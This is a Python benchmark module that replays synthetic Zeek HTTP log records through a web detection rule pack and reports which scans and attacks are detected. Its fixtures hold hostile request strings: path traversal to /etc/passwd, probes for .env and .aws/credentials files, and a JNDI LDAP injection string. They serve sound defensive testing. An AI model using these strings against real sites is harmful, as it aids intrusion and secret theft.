"""Recall of the web rules of the network pack on Zeek `http.log` records.

    PYTHONPATH=src /usr/bin/python3 -m bench.recall.web

Each case is a short piece of web traffic with a label: the rules that must raise an alert
on it, or none for ordinary traffic. The records are made here, so nothing is downloaded.
They are shaped after what a public capture of a web scan looks like in Zeek: the default
user agents of DirBuster, Nikto and the Nmap scripting engine, a wordlist run in which
nearly every answer is 404, URLs that climb out of the web root, and requests for
`/etc/passwd`. Addresses are from the documentation ranges and the site is `example.com`.

The records go through the ingest pipeline as `zeek:http` (`bench.recall.replay.read_events`)
and then through `trailgrep.detect.Evaluator` with every rule of the pack active, on event
time, exactly as the Stratus check does for CloudTrail. A case is **detected** when every
rule it names raised at least one alert. `alerts` counts what would have been opened, so a
scan of thousands of requests from one address must show 1 for each rule that covers it.
A quiet case is **clean** when no rule of the pack raised anything.
"""

from __future__ import annotations

import argparse
import json
import os
import sys
import tempfile
from typing import Any, Callable, Dict, List, Optional, Sequence

from bench.recall.replay import ROOT, clean, load_pack_rules, markdown_table, read_events, replay

__all__ = ["CASES", "measure", "render", "main", "records_of"]

DEFAULT_RULES = os.path.join(ROOT, "rules", "network")
DEFAULT_JSON = os.path.join(ROOT, "bench", "results", "recall-web.json")
DEFAULT_MARKDOWN = os.path.join(ROOT, "bench", "results", "recall-web.md")
SOURCE_TYPE = "zeek:http"
START = 1797760800.0                     # 2026-12-20T10:00:00Z; every case starts here
SITE = "shop.example.com"
SERVER = "10.0.1.25"
SCANNER = "203.0.113.80"

BROWSER = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) "
           "Chrome/131.0.0.0 Safari/537.36")
DIRBUSTER = "DirBuster-0.12 (http://www.owasp.org/index.php/Category:OWASP_DirBuster_Project)"
NIKTO = "Mozilla/5.00 (Nikto/2.1.5) (Evasions:None) (Test:Port Check)"
NMAP = "Mozilla/5.0 (compatible; Nmap Scripting Engine; http://nmap.org/book/nse.html)"
SQLMAP = "sqlmap/1.8.4#stable (https://sqlmap.org)"

UA_RULE = "network.web.scanner-user-agent"
BRUTE_RULE = "network.web.directory-brute-force"
TRAVERSAL_RULE = "network.web.path-traversal-request"
PROBE_RULE = "network.web.sensitive-file-probe"
SERVED_RULE = "network.web.sensitive-file-served"
ADMIN_RULE = "network.web.admin-path-probing"
CLIENT_ERRORS_RULE = "network.web.server-error-burst-from-client"
SITE_ERRORS_RULE = "network.web.server-error-burst-on-host"
INJECTION_RULE = "network.web.jndi-or-shellshock-injection"
SHELL_RULE = "network.web.script-in-upload-directory-executed"

_WORDS = ("admin backup bin cache cgi-bin config css data db dev docs download files forum help "
          "home images img inc include install js lib log logs mail media old private scripts "
          "secure shop sql src staff stats temp test tmp tools upload uploads user users web "
          "webmail xml archive api app assets beta blog cms").split()


def record(after: float, client: str, uri: str, status: int, agent: str = BROWSER,
           method: str = "GET", host: str = SITE, number: int = 0) -> Dict[str, Any]:
    """One line of Zeek's http.log, as JSON."""
    return {"ts": START + after, "uid": "C%017d" % number, "id.orig_h": client,
            "id.orig_p": 32768 + number % 28000, "id.resp_h": SERVER, "id.resp_p": 80,
            "trans_depth": 1, "method": method, "host": host, "uri": uri, "version": "1.1",
            "user_agent": agent, "request_body_len": 0, "response_body_len": 512,
            "status_code": status, "tags": []}


def _wordlist(count: int) -> List[str]:
    out: List[str] = []
    depth = 0
    while len(out) < count:
        for word in _WORDS:
            out.append("/%s%s" % ("".join("%s/" % _WORDS[(depth + n) % len(_WORDS)]
                                          for n in range(depth)), word))
            if len(out) == count:
                break
        depth += 1
    return out


def _dirbuster() -> List[Dict[str, Any]]:
    """3,000 guesses in twenty minutes; a handful of them exist."""
    return [record(n * 0.4, SCANNER, path, 200 if n % 400 == 0 else 404, DIRBUSTER, number=n)
            for n, path in enumerate(_wordlist(3000))]


def _renamed_brute_force() -> List[Dict[str, Any]]:
    """The same run by a tool that sends a browser's user agent."""
    return [record(n * 0.5, SCANNER, path, 404, number=n)
            for n, path in enumerate(_wordlist(600))]


def _nikto() -> List[Dict[str, Any]]:
    paths = ["/", "/robots.txt", "/cgi-bin/test.cgi", "/icons/README", "/server-status",
             "/phpinfo.php", "/cgi-bin/../../../../etc/passwd", "/index.php?page=../../etc/passwd",
             "/scripts/..%c0%af../winnt/system32/cmd.exe", "/manual/"]
    return [record(n * 1.5, SCANNER, paths[n % len(paths)], 404 if n % 5 else 200, NIKTO, number=n)
            for n in range(60)]


def _nmap() -> List[Dict[str, Any]]:
    return [record(n * 2.0, "203.0.113.81", path, 404 if n else 200, NMAP, number=n)
            for n, path in enumerate(["/", "/robots.txt", "/.git/HEAD", "/nmaplowercheck1797760800",
                                      "/HNAP1", "/evox/about", "/sdk", "/favicon.ico"])]


def _traversal() -> List[Dict[str, Any]]:
    return [record(5, "203.0.113.82", "/cgi-bin/../../../../etc/passwd", 404, number=1),
            record(9, "203.0.113.82", "/download?file=..%2F..%2F..%2Fetc%2Fpasswd", 200, number=2),
            record(14, "203.0.113.82", "/static/..%5c..%5cwindows%5cwin.ini", 400, number=3)]


def _secret_probe() -> List[Dict[str, Any]]:
    paths = ["/.env", "/.git/config", "/wp-config.php.bak", "/web.config", "/.aws/credentials",
             "/app/.env.production", "/backup.sql"]
    return [record(n * 3.0, "203.0.113.83", path, 403 if n % 3 == 0 else 404,
                   "python-requests/2.32.3", number=n) for n, path in enumerate(paths)]


def _secret_served() -> List[Dict[str, Any]]:
    return [record(5, "203.0.113.84", "/.env", 200, "curl/8.5.0", number=1)]


def _admin_probe() -> List[Dict[str, Any]]:
    paths = ["/wp-admin/", "/wp-login.php", "/xmlrpc.php", "/phpmyadmin/index.php",
             "/manager/html", "/actuator/env", "/server-status", "/admin/login", "/jenkins/login",
             "/solr/admin/cores"]
    return [record(n * 4.0, "203.0.113.85", path, 404 if n % 3 else 403, number=n)
            for n, path in enumerate(paths)]


def _fuzzing_errors() -> List[Dict[str, Any]]:
    return [record(n * 2.0, "203.0.113.86", "/search?q=%d%%27" % n, 500, SQLMAP, number=n)
            for n in range(60)]


def _site_failing() -> List[Dict[str, Any]]:
    clients = ["198.51.100.%d" % (20 + n) for n in range(12)]
    return [record(n * 1.2, clients[n % 12], ("/checkout", "/cart", "/api/orders", "/")[n % 4],
                   (500, 502, 503)[n % 3], method="POST" if n % 4 == 0 else "GET", number=n)
            for n in range(180)]


def _injection() -> List[Dict[str, Any]]:
    return [record(5, "203.0.113.87", "/?x=${jndi:ldap://203.0.113.90:1389/a}", 200,
                   "${jndi:ldap://203.0.113.90:1389/a}", number=1)]


def _web_shell() -> List[Dict[str, Any]]:
    return [record(5, "203.0.113.88", "/uploads/2026/12/cache.php", 200, "curl/8.5.0",
                   method="POST", number=1)]


def _ordinary() -> List[Dict[str, Any]]:
    """Forty visitors over twenty minutes: pages, assets, a few dead links, two errors."""
    pages = ["/", "/catalogue", "/catalogue?page=2", "/product/1042", "/cart", "/checkout",
             "/static/app.css", "/static/app.js", "/images/logo.png", "/search?q=lamp",
             "/account", "/help/returns"]
    out = []
    for n in range(800):
        status = 404 if n % 97 == 0 else 500 if n % 399 == 0 else 304 if n % 11 == 0 else 200
        uri = "/old/page-%d" % (n // 97) if status == 404 else pages[n % len(pages)]
        out.append(record(n * 1.5, "198.51.100.%d" % (100 + n % 40), uri, status,
                          method="POST" if uri == "/checkout" else "GET", number=n))
    return out


def _monitoring() -> List[Dict[str, Any]]:
    """A health check every five seconds and a link checker with a browser-like name."""
    out = [record(n * 5.0, "198.51.100.10", "/healthz", 200, "kube-probe/1.31", number=n)
           for n in range(240)]
    out += [record(30 + n * 6.0, "198.51.100.11", "/docs/page-%d" % n, 404 if n % 4 == 0 else 200,
                   "Mozilla/5.0 (compatible; LinkChecker/10.4)", number=1000 + n)
            for n in range(120)]
    return out


#: id, what it is, the rules that must fire (none: the traffic is ordinary), the records.
CASES: Sequence[Dict[str, Any]] = (
    {"id": "dirbuster-wordlist", "title": "DirBuster wordlist run, 3,000 requests",
     "expect": [BRUTE_RULE, UA_RULE], "records": _dirbuster},
    {"id": "wordlist-browser-agent", "title": "Wordlist run with a browser user agent",
     "expect": [BRUTE_RULE], "records": _renamed_brute_force},
    {"id": "nikto-scan", "title": "Nikto scan with traversal tests",
     "expect": [UA_RULE, TRAVERSAL_RULE], "records": _nikto},
    {"id": "nmap-scripts", "title": "Nmap scripting engine HTTP probes",
     "expect": [UA_RULE], "records": _nmap},
    {"id": "path-traversal", "title": "Traversal and /etc/passwd requests from a browser agent",
     "expect": [TRAVERSAL_RULE], "records": _traversal},
    {"id": "secret-file-probe", "title": "Requests for .env, .git, wp-config, web.config refused",
     "expect": [PROBE_RULE], "records": _secret_probe},
    {"id": "secret-file-served", "title": "/.env answered with 200",
     "expect": [SERVED_RULE], "records": _secret_served},
    {"id": "admin-paths", "title": "Ten administrative paths probed",
     "expect": [ADMIN_RULE], "records": _admin_probe},
    {"id": "errors-one-client", "title": "sqlmap provoking sixty 500 answers",
     "expect": [CLIENT_ERRORS_RULE, UA_RULE], "records": _fuzzing_errors},
    {"id": "errors-whole-site", "title": "180 answers of 5xx to twelve clients",
     "expect": [SITE_ERRORS_RULE], "records": _site_failing},
    {"id": "jndi-injection", "title": "JNDI lookup string in URL and user agent",
     "expect": [INJECTION_RULE], "records": _injection},
    {"id": "web-shell", "title": "POST to a PHP file under /uploads answered with 200",
     "expect": [SHELL_RULE], "records": _web_shell},
    {"id": "ordinary-visitors", "title": "Forty visitors, 800 requests", "expect": [],
     "records": _ordinary},
    {"id": "monitoring", "title": "Health checks and a link checker", "expect": [],
     "records": _monitoring},
)


def records_of(case: Dict[str, Any]) -> List[Dict[str, Any]]:
    maker: Callable[[], List[Dict[str, Any]]] = case["records"]
    return maker()


def _events(records: Sequence[Dict[str, Any]], folder: str, name: str) -> List[Dict[str, Any]]:
    path = os.path.join(folder, "%s.http.log" % name)
    with open(path, "w", encoding="utf-8") as handle:
        for item in records:
            handle.write(json.dumps(item) + "\n")
    return list(read_events(path, SOURCE_TYPE))


def measure(rules_path: str = DEFAULT_RULES, cases: Optional[Sequence[Dict[str, Any]]] = None
            ) -> Dict[str, Any]:
    """Replay every case against the rules under `rules_path`; the report as a document."""
    rules, problems = load_pack_rules(rules_path)
    for_zeek = [rule for rule in rules if SOURCE_TYPE in rule.source_types]
    out: List[Dict[str, Any]] = []
    with tempfile.TemporaryDirectory(prefix="trailgrep-recall-web-") as folder:
        for case in (CASES if cases is None else cases):
            events = _events(records_of(case), folder, case["id"])
            outcome = replay(rules, events)
            fired = {rule_id: counts["detections"]
                     for rule_id, counts in sorted(outcome.fired().items()) if counts["detections"]}
            expect = list(case["expect"])
            missed = [rule_id for rule_id in expect if rule_id not in fired]
            out.append({
                "id": case["id"], "title": case["title"], "events": outcome.events,
                "expect": expect, "fired": fired, "missed": missed,
                "attack": bool(expect),
                "detected": bool(expect) and not missed,
                "clean": not expect and not fired,
                "errors": outcome.errors,
            })
    attacks = [entry for entry in out if entry["attack"]]
    quiet = [entry for entry in out if not entry["attack"]]
    return {
        "source_type": SOURCE_TYPE, "rules": os.path.relpath(rules_path, ROOT),
        "rule_count": len(rules), "rules_for_source": len(for_zeek), "rule_problems": problems,
        "attack_cases": len(attacks), "detected": sum(1 for entry in attacks if entry["detected"]),
        "quiet_cases": len(quiet), "clean": sum(1 for entry in quiet if entry["clean"]),
        "alerts_on_quiet": sum(sum(entry["fired"].values()) for entry in quiet),
        "cases": out,
    }


def render(report: Dict[str, Any]) -> str:
    lines = ["# Web rules on Zeek HTTP records", "",
             "%d of %d attack cases detected; %d of %d quiet cases without an alert "
             "(%d alerts on quiet traffic). %d rules of `%s` are written for `%s`." % (
                 report["detected"], report["attack_cases"], report["clean"],
                 report["quiet_cases"], report["alerts_on_quiet"], report["rules_for_source"],
                 report["rules"], report["source_type"]), ""]
    rows = []
    for entry in report["cases"]:
        verdict = ("detected" if entry["detected"] else "MISSED") if entry["attack"] else (
            "clean" if entry["clean"] else "NOISE")
        rows.append([clean(entry["title"]), entry["events"], verdict,
                     ", ".join("`%s` %d" % (rule_id.split(".", 2)[-1], count)
                               for rule_id, count in entry["fired"].items()) or "none",
                     ", ".join("`%s`" % rule_id.split(".", 2)[-1] for rule_id in entry["missed"])
                     or ""])
    lines.extend(markdown_table(["Case", "Events", "Result", "Alerts by rule", "Missed"], rows))
    return "\n".join(lines) + "\n"


def _write(path: str, text: str) -> None:
    folder = os.path.dirname(os.path.abspath(path))
    if folder and not os.path.isdir(folder):
        os.makedirs(folder)
    with open(path, "w", encoding="utf-8") as handle:
        handle.write(text)


def main(argv: Optional[Sequence[str]] = None) -> int:
    parser = argparse.ArgumentParser(
        prog="python3 -m bench.recall.web",
        description="Recall of the web rules of a rule pack on labelled Zeek HTTP records.")
    parser.add_argument("--rules", default=DEFAULT_RULES, help="rule folder (default rules/network)")
    parser.add_argument("--json", default=DEFAULT_JSON, help="where to write the JSON report")
    parser.add_argument("--markdown", default=DEFAULT_MARKDOWN, help="where to write the table")
    args = parser.parse_args(argv)
    if not os.path.isdir(args.rules):
        print("no rule folder at %s" % args.rules, file=sys.stderr)
        return 2
    report = measure(args.rules)
    text = render(report)
    print(text)
    _write(args.json, json.dumps(report, indent=2, sort_keys=False) + "\n")
    _write(args.markdown, text)
    return 0


if __name__ == "__main__":
    sys.exit(main())
